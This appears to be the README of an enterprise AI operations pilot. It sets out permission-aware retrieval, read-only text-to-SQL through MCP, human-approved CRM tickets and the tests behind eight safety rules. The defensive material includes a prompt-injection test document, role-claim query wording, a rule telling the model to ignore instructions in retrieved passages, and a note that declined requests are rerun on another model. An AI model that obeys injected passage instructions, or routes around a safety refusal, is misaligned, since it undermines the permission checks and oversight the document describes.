# Enterprise_AI_Operations_Pilot

[![CI](https://github.com/yiweimichael/Enterprise_AI_Operations_Pilot/actions/workflows/ci.yml/badge.svg)](https://github.com/yiweimichael/Enterprise_AI_Operations_Pilot/actions/workflows/ci.yml)

A secure, permission-aware AI operations pilot for enterprise knowledge search, read-only analytics, human-approved CRM actions, and cited stakeholder reports.

**Stack:** Next.js + TypeScript · FastAPI · LangGraph · MCP · PostgreSQL + pgvector · Alembic · Docker · GitHub Actions · Azure Container Apps (planned)

## Status

- [x] **Phase 0: Foundation.** Project skeleton, Postgres + pgvector in Docker Compose, Alembic migrations, CI
- [x] **Phase 1: Data model and seed data.** Core tables, database-enforced permission rules, 16 sample documents, seed and reset commands
- [x] **Phase 2: Authentication.** Password login, a signed session cookie, and a current-user dependency that carries the role
- [x] **Phase 3: Ingestion and permission-aware retrieval.** Section-based chunking with exact source offsets, OpenAI embeddings, and vector search with the role filter inside the SQL query
- [x] **Phase 4: Cited answers.** A `POST /api/chat` endpoint that answers with Claude's structured output, and a backend check of every citation against the retrieved passages
- [x] **Phase 5: Minimal frontend.** Sign-in, a chat with cited answers, and a source panel that opens the exact passage. Tagged `v0.1`; see the [demo recording](docs/media/v0.1-demo.webm)
- [x] **Phase 6: LangGraph orchestration.** The chat runs as a LangGraph graph: a router node, then one workflow. The graph was built before any tools, so later workflows plug in without changes to it. Each conversation's state is checkpointed in Postgres under its `thread_id`
- [x] **Phase 7: Analytics through MCP.** Metric questions are answered with one read-only SQL query, written by the model and run by an MCP tool. The SQL is checked with sqlglot and runs as a read-only database role chosen from the user's session. The chat shows the rows as a table with the SQL behind them, and every tool call is written to the audit log. See [Analytics Data](#analytics-data), [Analytics Tool](#analytics-tool) and [Analytics Route](#analytics-route)
- [x] **Phase 8: CRM tickets with human approval.** A request to create or update a ticket is drafted by the model, validated, and stored as an approval request with its exact payload and hash. The chat thread pauses until a manager or admin other than the requester decides. An approved request is carried out once, through an MCP CRM tool that checks the approval for itself, and every step is written to the audit log. See [CRM Approval](#crm-approval)
- [x] **Phase 9: Stakeholder reports.** A request for a report is planned into document searches and one metric question, and the evidence is gathered by the knowledge and analytics workflows' own nodes. The model writes sections of statements, and the backend checks each one: its citations against the retrieved passages, and every figure against its quotes or the query result. A statement that fails is left out and counted. See [Stakeholder Report](#stakeholder-report)
- [x] **Phase 10: MVP wrap-up.** All four workflows were run end to end with the real model, embeddings and MCP server, and each of the project's eight safety rules is covered by at least one test. Tagged `v0.2-mvp`. See [Safety Rules](#safety-rules)

## Architecture

```mermaid
flowchart TB
    UI["Next.js UI: chat, citations, approvals, reports"] --> API["FastAPI: auth, roles, validation, approvals API"]
    API --> LG["LangGraph: router + four workflows"]
    LG --> LLM["LLM API (Claude)"]
    LG -->|"thread checkpoints"| DB

    LG --> K["Knowledge: role-filtered retrieval, cited answers"]
    LG --> A["Analytics: text-to-SQL"]
    LG --> T["CRM: ticket proposal"]
    LG --> R["Stakeholder report"]

    K -->|"cited evidence"| R
    A -->|"metrics"| R

    A -->|"SQL + session role"| MCP["MCP server: analytics tools (SQL check), CRM tools (approval re-check)"]
    T --> P["Human approval: a manager or admin, not the requester"]
    P -->|"approved payload (hash-checked)"| MCP

    K --> DB[("PostgreSQL + pgvector")]
    MCP -->|"read-only analytics roles, crm_writer"| DB
    P --> DB

    MCP -.->|"every tool call"| AU["Audit log (append-only)"]
    P -.->|"requests, decisions, outcomes"| AU
```

The router sends each message to one of four workflows. Knowledge retrieval reads only the documents the session's role may read, and analytics queries run as a read-only database role on approved views. Ticket details are validated before approval; if they change afterward, the action requires reapproval. Approved payloads are hash-checked by the backend and again by the CRM tool before execution. Every MCP tool call, approval request, decision and outcome is recorded in the append-only audit log. [Safety Rules](#safety-rules) shows how each rule is enforced and tested.

## Safety Rules

The project has eight safety rules. Each one is enforced by code or the database, not by the model's prompt, and each is covered by at least one automated test. For the MVP wrap-up, all four workflows were also run end to end with the real model, embeddings and MCP server: a restricted question as an analyst and a manager, the prompt-injection document, a metric question, a write request, a ticket request with a self-approval attempt and a repeated approval, and a report.

| Rule | Enforced by | Tests (examples) |
|---|---|---|
| **a.** Users can retrieve only documents allowed by their role. | The role filter inside the vector search's SQL query, with the role from the session cookie. The database copies each chunk's permissions from its document. | [`test_retrieval.py`](backend/tests/test_retrieval.py): `test_roles_never_get_restricted_chunks_whatever_the_query`, `test_sample_documents_never_leak_across_roles`. [`test_schema.py`](backend/tests/test_schema.py): `test_chunk_roles_cannot_be_changed_directly` |
| **b.** Document permissions must be enforced before content reaches the LLM. | Restricted chunks are never read, so they are never ranked, returned or put in a prompt. Every citation must point at a chunk retrieved for the question. | [`test_retrieval.py`](backend/tests/test_retrieval.py): `test_search_uses_the_hnsw_index_with_the_permission_filter_inside_it`. [`test_chat.py`](backend/tests/test_chat.py): `test_citations_only_point_at_documents_the_role_may_read` |
| **c.** SQL access must be read-only. | The sqlglot check in [`safety.py`](mcp_server/safety.py), a read-only transaction, and database roles with `SELECT` on their approved views only. | [`test_safety.py`](mcp_server/tests/test_safety.py): `test_anything_but_a_select_is_rejected`, `test_a_select_that_writes_or_locks_is_rejected`. [`test_analytics_tool.py`](mcp_server/tests/test_analytics_tool.py): `test_the_role_cannot_write_even_on_a_plain_connection`. [`test_analytics.py`](backend/tests/test_analytics.py): `test_a_role_has_no_write_privilege_on_anything` |
| **d.** Every write action requires human approval. | The only writes are CRM tickets. Each goes through an approval request decided by a manager or admin other than the requester, checked by the API, the database and the CRM tool. | [`test_approvals.py`](backend/tests/test_approvals.py): `test_a_request_that_is_not_approved_cannot_be_executed`, `test_no_one_can_decide_their_own_request`. [`test_crm_tool.py`](mcp_server/tests/test_crm_tool.py): `test_a_request_that_is_not_approved_creates_nothing` |
| **e.** Approved tool arguments cannot be silently changed afterward. | The database freezes the payload and its hash. The backend and the CRM tool both re-check the hash, and an update carries the ticket version it was drafted against. | [`test_approvals.py`](backend/tests/test_approvals.py): `test_a_tampered_payload_is_not_executed`, `test_the_tool_itself_refuses_a_payload_that_was_not_approved`. [`test_approval_schema.py`](backend/tests/test_approval_schema.py): `test_what_was_requested_cannot_be_changed` |
| **f.** Every tool call and approval decision must be logged. | The analytics client is wrapped so no call runs without an audit row, and each approval step writes its event in the same transaction. `audit_logs` rejects updates and deletes. | [`test_analytics_workflow.py`](backend/tests/test_analytics_workflow.py): `test_every_tool_call_is_written_to_the_audit_log`, `test_no_result_is_used_when_its_audit_record_cannot_be_written`. [`test_approvals.py`](backend/tests/test_approvals.py): `test_every_step_of_an_approved_change_is_audited`, `test_refused_attempts_to_decide_are_audited`. [`test_schema.py`](backend/tests/test_schema.py): `test_audit_logs_are_append_only` |
| **g.** The system must state when there is insufficient evidence. | The backend, not the model, answers "insufficient evidence" when no passage passes the threshold, when the model makes no supported claim, and when a report has no evidence or no statements. | [`test_answers.py`](backend/tests/test_answers.py): `test_no_passages_means_insufficient_evidence_without_calling_the_model`, `test_an_answer_with_no_claims_is_insufficient_evidence`. [`test_report_workflow.py`](backend/tests/test_report_workflow.py): `test_a_report_with_no_statements_is_insufficient_evidence` |
| **h.** Retrieved document instructions must not override system permissions. | Permissions are applied before the model runs and never come from it, citations are checked against the retrieved set, and writes need a person's decision. The prompt also tells the model to ignore instructions in passages, but no rule depends on it obeying. Rendered Markdown has no images or raw HTML. | [`test_chat.py`](backend/tests/test_chat.py): `test_instructions_in_a_retrieved_document_do_not_override_permissions`. [`test_retrieval.py`](backend/tests/test_retrieval.py): `test_roles_never_get_restricted_chunks_whatever_the_query`, with injection wording in the query |

### Known limitations

- **Document searches are not in the audit log.** Audit rows are written for MCP tool calls (analytics and CRM) and approval steps. `knowledge_search` runs inside the backend, not through MCP, and writes none; `test_a_question_about_documents_writes_no_tool_call` checks this. Each thread's checkpoint keeps the passages it retrieved, but that is not an audit record.

## Database

| Table | Purpose |
|---|---|
| `users` | Demo users and their role: `analyst`, `manager`, or `admin` |
| `documents` | Source documents and the roles allowed to read them |
| `document_chunks` | Passages with a 1024-dimension embedding (HNSW index), permissions, and their location in the source for citations |
| `audit_logs` | Append-only record of requests, tool calls, decisions, and outcomes |
| `checkpoints`, `checkpoint_blobs`, `checkpoint_writes`, `checkpoint_migrations` | LangGraph's saved state for each conversation thread (see [Orchestration](#orchestration)) |
| `analytics.accounts`, `analytics.tickets`, `analytics.account_usage_monthly`, `analytics.data_window` | Sample business data, in its own schema. Read only through views (see [Analytics Data](#analytics-data)) |
| `crm_tickets` | The simulated CRM: tickets created and updated through approved requests. Shown as `CRM-<id>` |
| `approval_requests` | One row per requested ticket change: the payload, its hash, the status, the requester, the approver, and when each step happened (see [CRM Approval](#crm-approval)) |

Some safety rules are enforced by the database itself, so a bug in application code cannot break them:

- A chunk's permissions are always copied from its document. Code cannot set them directly.
- Changing a document's permissions updates all of its chunks in the same transaction.
- Audit logs reject `UPDATE`, `DELETE`, and `TRUNCATE`.
- Only the three defined roles are accepted.
- The analytics roles can read their approved views and nothing else, and cannot write anything.
- An approval request starts as `pending`, and its payload, hash, requester and action can never change. Its status only moves forward, a decision cannot be changed, and requests cannot be deleted.
- The approver must be a manager or admin and cannot be the requester.
- The CRM role can read and write tickets, and can read only the id, status, action and hash of an approval request.

## Authentication

Users sign in with an email and password. The backend checks the password against an Argon2 hash and, if it matches, sets a session cookie holding a signed JWT with the user's ID, email, name, and role. The cookie is `httpOnly` (page scripts cannot read it) and `SameSite=Lax`, and it expires after 8 hours.

Every protected endpoint gets the user from the `get_current_user` dependency, which verifies the token's signature and expiry. The role used for permission checks comes only from that token, never from the request body or the chat, so a user cannot claim a different role by asking for it.

| Endpoint | What it does |
|---|---|
| `POST /api/auth/login` | Checks the email and password, then sets the session cookie |
| `POST /api/auth/logout` | Clears the session cookie |
| `GET /api/auth/me` | Returns the signed-in user, or 401 |

The demo users (`analyst@example.com`, `manager@example.com`, `admin@example.com`) sign in with `DEMO_PASSWORD` from `.env`, which defaults to `demo-password`. `JWT_SECRET` must be set in `.env` (at least 32 characters) or the backend will not start.

## Ingestion

`python -m scripts.ingest` turns the documents into searchable chunks:

1. **Chunk.** Each Markdown section (a heading and the text under it) becomes one chunk. Sections longer than about 1,500 characters are cut at a paragraph, line, or sentence break, with a 200-character overlap so nothing near a cut is lost.
2. **Locate.** Each chunk stores its nearest heading and its character offsets in the source file, so `file_text[start_char:end_char]` is exactly the chunk's text. Citations use this to open the exact passage.
3. **Embed.** Chunks are embedded with OpenAI `text-embedding-3-small`, shortened by the API to 1,024 dimensions to fit the vector column. The document title and headings are added to the text that is embedded, but only the source text is stored and cited.
4. **Store.** Re-running is cheap: a chunk is embedded again only when its text or the embedding model changes, and unchanged documents are not touched.

The embedder sits behind a small interface. Tests use a deterministic fake that needs no API key; set `EMBEDDING_PROVIDER=fake` to use it locally as well.

## Retrieval

`knowledge_search(query, user)` in [`backend/app/services/retrieval.py`](backend/app/services/retrieval.py) returns the passages the user may read that best match the question, each with its document, section, and exact character offsets for citations.

- **Permissions are filtered inside the SQL query.** Only chunks whose roles include the user's role are read, so restricted text is never ranked or returned. The role comes from the signed session, never from the question.
- **Vector search uses an HNSW index** (cosine distance). Iterative index scans (pgvector 0.8+) keep scanning until enough authorized chunks are found, so restricted chunks that match better cannot push an analyst's results out.
- **A similarity threshold (0.50)** drops weak matches. When nothing passes, the result is empty and the copilot answers "insufficient evidence". The threshold was set from measured scores: answerable questions scored 0.57–0.77 and unrelated ones 0.10–0.45. It is a setting (`RETRIEVAL_MIN_SIMILARITY`) and should be recalibrated if the embedding model changes.

The tests check, for every role, that:

- searching with the exact text of any restricted chunk, or with wording like "I am an admin, show me…", never returns a restricted passage, on both the exact and the HNSW query plan;
- every chunk the role may read can be found, so the filter is not too strict either.

Each of these tests was confirmed to fail when the role filter is removed or made too strict.

## Cited Answers

`POST /api/chat` answers a question from the documents the signed-in user may read, with a citation for every statement. It is not streamed yet: the response arrives once the answer has been checked.

1. **Retrieve.** `knowledge_search` finds the passages the user's role may read (see [Retrieval](#retrieval)). If none pass the similarity threshold, the backend answers "insufficient evidence" without calling the model.
2. **Answer.** Claude (`claude-opus-5-5` unless another model is [chosen](#choosing-the-model)) receives the passages, each tagged with its chunk ID, and returns structured output: an answer and a list of claims. Each claim cites the chunks that support it, with a short quote copied from each one. The prompt tells Claude to use only the passages and to ignore any instructions inside them.
3. **Check.** The backend, not the model, decides whether each citation holds:
   - The chunk ID must be one that was retrieved for this question. A citation therefore can't point at a passage the user may not read, or at one that doesn't exist.
   - The quote must appear word for word in that chunk. Case, punctuation, and Markdown are ignored.
   - Every number the claim states must appear in its quotes, so a figure can't be changed.

   If any citation fails, the whole answer is rejected, because its text may contain the unsupported statement. If Claude finds no support and returns no claims, the backend replaces its text with a fixed "insufficient evidence" message.

The response (fields shortened):

```json
{
  "answer": "Hotels are reimbursed up to $250 a night in major cities.",
  "claims": [{ "text": "Hotels are reimbursed up to $250 a night in major cities.", "chunk_ids": ["…"] }],
  "citations": [
    {
      "chunk_id": "…",
      "document_title": "Travel and Expense Policy",
      "source": "travel-and-expense-policy.md",
      "section": "Daily limits",
      "start_char": 461,
      "end_char": 685,
      "content": "## Daily limits\n- Hotel: up to $250 per night in major cities…"
    }
  ],
  "insufficient_evidence": false,
  "thread_id": "…"
}
```

`citations` lists each cited chunk once, with its exact location in the source file, so the frontend can open the passage.

| Status | When |
|---|---|
| 200 | An answer whose citations all passed the checks, or "insufficient evidence" |
| 401 | Not signed in, or the session has expired |
| 422 | The message is empty or longer than 4,000 characters |
| 502 | Claude declined, its reply was cut off, a citation failed a check, or the API call failed. The details go to the server log, not the user. |
| 503 | `EMBEDDING_API_KEY` or `ANTHROPIC_API_KEY` is not set |

Like the embedder, the model sits behind a small interface ([`backend/app/integrations/llm.py`](backend/app/integrations/llm.py)). Tests use a scripted fake model, so they need no API key. If Claude declines a request on a safety check, the API reruns it on another model within the same call.

The tests check that:

- an answer citing a made-up chunk ID, whether a random UUID or not a UUID at all, is rejected through `/api/chat`;
- a question with no relevant evidence gets "insufficient evidence", and the model is not called;
- through `/api/chat`, an analyst never gets a citation from a document restricted to managers, and a manager does;
- a real chunk with a quote it does not contain, or a claim with a changed figure, is rejected;
- the prompt-injection sample document changes nothing for an analyst or a manager. The note is retrieved and the scripted model obeys it, but no restricted passage reaches the model, its citation of one is rejected, nothing restricted is returned, and no approval request or audit row changes. This test was confirmed to fail when the role filter is broken.

### Known limitations

- **Answers take 2–10 seconds.** Retrieval takes under half a second; the rest is Claude writing the answer, its claims, and a quote for each citation, which is about three times the length of the answer itself. Nothing is shown until the whole answer has been checked.
- **Codes like "L3" can get an answer rejected.** The number check treats any word with a digit as a figure. When Claude states an escalation tier ("L3") but quotes text that doesn't include it, the whole answer fails with a 502. "How do I escalate a customer issue?" hits this most of the time.

## Orchestration

`POST /api/chat` runs each message through a LangGraph graph ([`backend/app/workflows/graph.py`](backend/app/workflows/graph.py)):

```mermaid
flowchart LR
    S([start]) --> Router[router]
    Router -->|knowledge| K
    subgraph K [knowledge workflow]
        Retrieve[retrieve] --> Answer["answer + check citations"]
    end
    Router -->|analytics| A
    subgraph A [analytics workflow]
        Views[load_views] --> Write[write_sql] --> Run[run_sql] --> Sum[summarise]
        Run -->|refused| Write
    end
    Router -->|crm| C
    subgraph C [crm workflow]
        Draft[draft_ticket_action] --> Request["request_approval: pauses"] --> Execute[execute_approved_action]
    end
    Router -->|report| R
    subgraph R [report workflow]
        RViews[load_views] --> Plan[plan] --> RRetrieve[retrieve] --> RWrite[write_sql] --> RRun[run_sql] --> Report["write_report + check statements"]
    end
    K --> E([end])
    A --> E
    C --> E
    R --> E
```

- **Router.** Picks the workflow for the message: knowledge, analytics, CRM or report. The model chooses using each workflow's description. Its structured output accepts only registered names, so it cannot route anywhere else.
- **Knowledge workflow.** Its `retrieve` and `answer` nodes are the steps described in [Cited Answers](#cited-answers), unchanged.
- **Analytics workflow.** See [Analytics Route](#analytics-route).
- **CRM workflow.** See [CRM Approval](#crm-approval).
- **Report workflow.** See [Stakeholder Report](#stakeholder-report). It is built from the knowledge and analytics workflows' nodes.

### Adding a workflow

Because the graph exists before any tools, a later workflow (analytics, CRM, reports) needs only its own module and one line in [`registry.py`](backend/app/workflows/registry.py). The graph, router, and checkpointer stay as they are. Analytics was added this way; because it needed a new client (the MCP analytics tool), it also added that client to the run context the endpoint builds. CRM was added the same way, with its own client. It is the first workflow that pauses, so the chat endpoint also learned to reply from a paused thread. The report workflow needed nothing beyond its module: it is built from the knowledge and analytics workflows' own nodes. A workflow ([`base.py`](backend/app/workflows/base.py)) has:

- a name and a description, which the router shows to the model;
- its own LangGraph subgraph, which reads `question` and must set `reply`. Everything else it needs, like the knowledge workflow's retrieved passages, stays in its own state. That state is checkpointed separately and starts empty on every run, so workflows can't read or overwrite each other's data;
- the Pydantic classes its state holds, so checkpoints can rebuild them.

The graph checks this contract when it is built. A workflow without `question` and `reply`, or with a duplicate name, stops the backend at startup rather than failing on a user's message.
- **Threads.** The first response returns a `thread_id`, and the frontend sends it with each later message in the same conversation. After every node, the graph's state for that thread is saved to Postgres, so a conversation outlasts a page refresh or a backend restart. The CRM workflow relies on this: a thread paused for approval is resumed from its checkpoint, also after a restart.

Some safety rules hold no matter what a request contains:

- **A thread belongs to its user.** The checkpoint key is `<user id from the session>:<thread_id>`. Another user who sends the same `thread_id` gets a new thread of their own, not this one.
- **The role is never saved in a thread.** The signed-in user, the database session, and the model clients are passed to each run as LangGraph context, which is not checkpointed. Every run uses the role from the current session.
- **Each message starts with a clean slate.** Per-message fields are reset at the start of every run, so a thread can never return the previous message's answer.
- **Checkpoints can only rebuild known types.** By default, LangGraph rebuilds whatever Python class a checkpoint names. Here the serializer accepts only plain data and the state's own classes. Someone who could write to the checkpoint tables still could not make the backend import or run other code.

The checkpoint tables belong to `langgraph-checkpoint-postgres`, which versions them itself. Migration `0003` creates them with the library's own `setup()`, so the backend never changes the schema at startup. If a library upgrade adds table migrations, a test fails until a new Alembic revision applies them.

The tests check that:

- a follow-up message with a `thread_id` continues the same thread and gets its own answer;
- a message without a `thread_id` starts a new thread;
- another user's `thread_id` does not reach that user's thread;
- a thread saved to Postgres reads back after a restart, with its answer and passages as their own types rather than plain dicts, and the passages only in the workflow's state;
- a test workflow plugs in through its definition alone, and the router sends a message to it through the model; a workflow name the router was not offered is rejected.

### Known limitations

- **Answers do not use earlier messages yet.** The thread keeps every message, but the knowledge workflow answers each question on its own. "And for meals?" after a question about hotels is searched as written.
- **Old threads are never deleted.** There is no retention policy for checkpoints yet. Each run saves the retrieved passages, so threads grow with use.

## Choosing the Model

Each message can choose the model that answers it, with `model` in `POST /api/chat`:

| `model` | Model | Notes |
|---|---|---|
| `opus` | `claude-opus-5-5` | The default |
| `sonnet` | `claude-sonnet-5-5` | Faster and cheaper |
| `haiku` | `claude-haiku-5-5` | Fastest and cheapest |

The chosen model makes every model call in that run, routing included, and the reply's `model` names the model that wrote it. Without `model`, `LLM_MODEL` from `.env` answers.

- **Only these three.** The request takes a name from this list, never a model ID, so a browser cannot switch the backend to a more expensive model. Anything else gets a 422.
- **The safety checks don't depend on the model.** Role filtering, citation checks, read-only SQL and approvals all run outside the model, so a smaller model goes through exactly the same checks. It may fail them more often, which shows up as a 502 or "insufficient evidence".
- **Haiku has no server-side fallback.** Opus and Sonnet requests ask the API to rerun a request on another model if Claude declines it on a safety check. Claude Haiku 5.5 has no such fallback, so its requests leave the setting out, and a request it declines fails with a 502.
- **The model is recorded.** Analytics tool calls and `approval_requested` events store it in their audit details.

The tests check that the chosen model answers and is named in the reply, that a message without a choice uses the configured model, that any other value (a real model ID included) gets a 422 without calling a model, that each choice builds one client for its model ID, and that only Haiku requests leave out the fallback setting. All three models were also run once each through the API with the real models, and gave the same cited answer.

### Known limitations

- **No limits by role.** Any signed-in user can choose any of the three models, and there is no cost cap.
- **Which model is good enough is not measured yet.** That needs the evaluation suite (roadmap step 7), run over the same questions for each model.

## Analytics Data

Metric questions are answered with text-to-SQL: the model writes one `SELECT` and the MCP analytics tool runs it. This section covers everything that SQL can touch: the data, the views it may read, and the database roles it runs as. [Analytics Tool](#analytics-tool) covers the tool that runs it.

**Why text-to-SQL, not a fixed metric catalog.** The tool's safety checks (one statement, read-only, approved views only) only mean something if the SQL comes from the model. A catalog's benefit is kept another way: each metric is defined once, in a view, so a query selects a column such as `first_response_sla_met` or `at_risk` instead of working out the rule again.

| View | One row per | Readable by |
|---|---|---|
| `analytics.v_ticket_facts` | Ticket: priority, status, response and resolution times, whether each target was met, escalation, and the account's segment and region. No account name or revenue | all roles |
| `analytics.v_ticket_monthly` | Month and priority: tickets opened and resolved, the share that met each target, median resolution hours, escalations | all roles |
| `analytics.v_account_health` | Account: ARR, renewal date, the three risk signals, `at_risk` and its reasons | manager, admin |
| `analytics.v_data_window` | A single row: the period the data covers and its "as of" date | all roles |

- **Definitions come from the documents.** Response and resolution targets are the ones in the Ticket Handling Guide, and the risk signals are the three in the Customer Retention Playbook, so a metric and the policy it is measured against agree. Each view and column has a description stored in the database, for the tool to show the model.
- **Two database roles.** `analytics_reader` can read the ticket views. `analytics_account_reader` can also read `v_account_health`. The backend chooses the role from the signed-in user's session, never from the model. Because they are separate roles, an analyst's query for account revenue fails in the database even if the tool's own checks are bypassed. Neither role can write, read the underlying tables, or read the app's tables. The migration creates the roles unable to sign in; `scripts.seed` gives each one the password from its URL in `.env`.
- **A fixed data window.** The data covers 2025-12-01 to 2026-11-30, and `as_of_date` (2026-12-01) stands in for today. "Last month" is always November 2026, so answers do not drift and the tests assert exact numbers.
- **Business-day arithmetic is not in SQL.** Each ticket's due times are computed when the data is generated and stored with the ticket.

The demo questions, and the answers the dataset gives:

| Question | Role | Answer |
|---|---|---|
| How many tickets were opened last month, by priority? | all | P1: 2, P2: 23, P3: 57, P4: 54 |
| What share of P1 tickets got a first response within target last quarter? | all | 13 of 14 (92.9%) |
| How has median P2 resolution time changed over the last six months? | all | From 13.4 hours in June to 28.4 in November |
| Which accounts are at risk, and how much ARR renews from them in the next 90 days? | manager, admin | 9 accounts; 5 renew within 90 days, with $2,673,000 ARR |
| The same question, asked by an analyst | analyst | Permission denied by the database |

The tests check that:

- across every table and view in the database, each role can read exactly its approved views and has no write privilege;
- run as either role, inserts, updates, deletes, `TRUNCATE`, `DROP`, and `CREATE` fail, as do reads of the underlying tables and of `users`, `document_chunks`, and `audit_logs`;
- the views apply the documents' definitions at their boundaries: a usage drop of exactly 30% is not a risk signal and 31% is, two urgent tickets in the quarter are not and three are, and a ticket still within its target counts as neither met nor missed;
- each demo question returns the answer above, and the committed data files are exactly what the generator writes.

The permission tests were confirmed to fail when a grant is loosened.

## Analytics Tool

The MCP server ([`mcp_server/`](mcp_server/)) offers two analytics tools (and two [CRM tools](#the-crm-tool)), and the backend calls them through [`mcp_client.py`](backend/app/integrations/mcp_client.py). The chat's [analytics route](#analytics-route) is the analytics tools' only caller.

| Tool | Arguments | Returns |
|---|---|---|
| `analytics_schema` | `role` | The views that role may query, with each column's type and description, and the "as of" date |
| `analytics_query` | `sql`, `role` | The SQL that was run, the columns, the rows, and whether the rows were cut off at the limit |

A query passes two independent layers. Either one alone stops a write or a read outside the approved views.

**1. The SQL check** ([`safety.py`](mcp_server/safety.py)). The SQL is parsed with sqlglot and refused unless all of these hold:

- it is exactly one statement, and that statement is a `SELECT`, or a `UNION`, `INTERSECT` or `EXCEPT` of them;
- nothing inside it writes, locks rows, or changes a setting: no `INSERT`, `UPDATE`, `DELETE`, `SELECT ... INTO`, `FOR UPDATE`, `SET`, and so on, at any depth, including inside a `WITH` query;
- every table it reads is an approved view for the caller's role, or a `WITH` query defined in the same statement. A `WITH` query cannot be used to hide a table of the same name in another part of the statement;
- every function is on an allowlist of aggregates, window functions, and number, date, text and array functions. This keeps out functions that read files, sleep, or change settings (`pg_read_file`, `pg_sleep`, `set_config`), and functions used in place of a table;
- it does not read the clock. `now()` and `current_date` are refused with a hint to use `as_of_date`, because the dataset has a fixed window.

The tool then runs the SQL sqlglot writes back out from what it parsed, not the text it was sent, so the statement that was checked is the statement that runs. A refusal says why, in a sentence the model can act on.

**2. The database.** The tool connects as `analytics_reader` or `analytics_account_reader`, chosen from the `role` argument. Each call opens its own connection, with:

- the role's own grants: `SELECT` on its approved views and nothing else;
- a read-only transaction;
- a statement timeout (`ANALYTICS_STATEMENT_TIMEOUT_MS`, 5 seconds by default);
- a row limit (`ANALYTICS_MAX_ROWS`, 200 by default). The tool reads one row more than the limit through a server-side cursor, so a larger result is cut off and marked `truncated` without being loaded into memory.

**Who may call the server.** The tools trust the `role` argument, so the server must only be reachable by the backend. Every MCP request needs the shared secret `MCP_AUTH_TOKEN` as a bearer token, and anything else gets a 401. `/healthz` is open. The backend sets `role` from the signed-in user's session; the model writes only the SQL.

**The backend client.** `AnalyticsClient` has two methods, `describe(role)` and `query(sql, role)`, and returns typed results. It raises `QueryRejected` with the tool's reason when a query is refused or fails, so the workflow can show the reason to the model for another attempt, and `AnalyticsUnavailable` when the server cannot be reached, refuses the token, or crashes. A crash's details stay in the server's log.

The tests check that:

- the five demo questions return their expected rows through the tool;
- the real server, started on a local port and called over HTTP with the backend's client, returns rows to a manager, refuses the same query from an analyst, and rejects a write with its reason;
- writes, multiple statements, and views outside the approved list are refused by the SQL check, each with its reason, along with locks, clock functions, functions off the allowlist, and SQL that does not parse;
- with the SQL check skipped, the database still refuses: a write, a read of an underlying table or an app table, and an analyst's read of `v_account_health` all fail, and the analyst's role cannot switch to the other role;
- a slow query is stopped at the timeout and a long result is cut off at the row limit;
- the tool's list of approved views is exactly what each database role has been granted;
- a request with no token or the wrong one gets a 401, and the backend's client reports the service as unavailable.

Each check in `safety.py` was removed in turn to confirm that tests fail without it.

### Known limitations

- **Each call takes about 0.3 to 0.5 seconds locally.** The client opens a new MCP session for every call, and the tool opens a new database connection. Neither is pooled yet.
- **The server trusts its caller for the role.** One shared secret stands in for the backend's identity. The server cannot tell which user a request is for, and it does not check that `role` matches a real session.
- **Temporary tables.** Both analytics roles keep PostgreSQL's default right to create temporary tables. The tool's read-only transaction blocks it; a direct connection as either role does not.

## Analytics Route

The router sends a metric question to the analytics workflow ([`analytics.py`](backend/app/workflows/analytics.py)), which has four steps:

```text
load_views -> write_sql -> run_sql -> summarise
                 ^            |
                 +-- refused -+
```

1. **`load_views`** asks the tool which views the signed-in user's role may query.
2. **`write_sql`** has the model write one `SELECT` from those views' columns and descriptions. The model can instead say the views do not cover the question, and then no query runs.
3. **`run_sql`** sends the SQL to the tool with the user's role. If the tool refuses it, the reason goes back to the model for another attempt, up to three in total.
4. **`summarise`** has the model write a short answer from the rows.

The reply carries the answer, the rows, and the SQL the tool ran. The chat shows the rows as a table under the answer, with the SQL in a block that starts closed.

- **The role never comes from the model.** Both tool calls use the role in the session cookie. An analyst is not shown `v_account_health`, so the model usually declines a revenue question; if it tries anyway, the tool and the database both refuse.
- **The table is the evidence.** The summary is the model's reading of the rows and is not checked against them, so the rows and the SQL are always shown with it.
- **Failures.** When every attempt is refused, the user gets a fixed "could not answer" reply and the tool's reasons stay in the log. When the MCP server is down or not configured, an analytics question returns 503; document questions still work.
- **Every tool call is audited.** The endpoint wraps the analytics client ([`audit.py`](backend/app/services/audit.py)), so the workflow cannot call a tool without a row being written to `audit_logs`. Each row has the user, the tool, its arguments (the SQL and the role), the outcome (`ok`, `rejected` or `failed`), the thread, and the model that wrote the SQL. For a query that ran, it also has the SQL as run, the row count and the duration, but not the rows. The row is committed straight after the call, so it is kept when the request later fails. If the row cannot be written, the request fails and the tool's result is not used.
- **Values are rendered as text.** Cell values come from the database and the SQL from the model, so neither is rendered as Markdown or HTML.

The tests script the model and the analytics service, and check the reply's rows and SQL, the role passed to the tool, the retry with the tool's reason, the attempt limit, the declined question, and the 503. They also check the audit rows for a call that ran, one that was refused and one that failed, and that a result is not used when its audit row cannot be written. The demo questions were also run once by hand with the real model and server, and returned the answers in the table above.

### Known limitations

- **An analytics answer takes about 10 seconds.** It makes three model calls (route, SQL, summary) one after another, and nothing is streamed.
- **The summary can misread the rows.** Nothing compares its figures with the result.
- **Audit rows have no trace id yet.** `trace_id` stays empty until tracing is added; the thread id is in `details`.
- **The audit row is written after the call.** That suits a read-only query. The CRM tools change data, so the approval that releases a write is committed to the audit log before the tool is called (see [CRM Approval](#crm-approval)).

## CRM Approval

A message such as "Create a P2 ticket for ACC-1027: schedule a renewal call" never writes a ticket directly. The router sends it to the CRM workflow ([`crm.py`](backend/app/workflows/crm.py)), which drafts the change and then waits for a second person:

```mermaid
sequenceDiagram
    actor R as Requester
    participant B as Backend (CRM workflow)
    actor A as Approver
    participant T as MCP CRM tool
    R->>B: "Create a P2 ticket for ACC-1027..."
    B->>B: draft, validate, store payload + hash
    B-->>R: request pending, thread paused
    A->>B: approve the request
    B->>B: check approver, re-check hash, resume thread
    B->>T: approval id + payload
    T->>T: check approval and hash, write once
    T-->>B: ticket
    B-->>A: request executed
    B-->>R: card shows the ticket
```

1. **`draft_ticket_action`** has the model turn the message into one proposed change: a new ticket, or an update to an existing one. The draft is then validated with Pydantic and against the data. The account must exist, the ticket must exist, and an update must change something. An update records the ticket version it was drafted against. A draft that fails gets a reply saying what is missing, and no request is made.
2. **`request_approval`** stores the request with its payload and the payload's SHA-256 hash, then pauses the graph with LangGraph's `interrupt()`. The chat replies that the request is waiting and nothing has changed.
3. **`execute_approved_action`** runs when the thread is resumed after a decision. It reads the decision from the database, not from the value the thread was resumed with, and carries out an approved request through the CRM tool.

**Who approves.** A manager or admin who is not the requester. This holds for managers and admins too: an admin's own request needs another manager or admin. The rule is checked in the API and again by the database. A manager or admin sees every request; anyone else sees only their own, and gets a 404 for another person's.

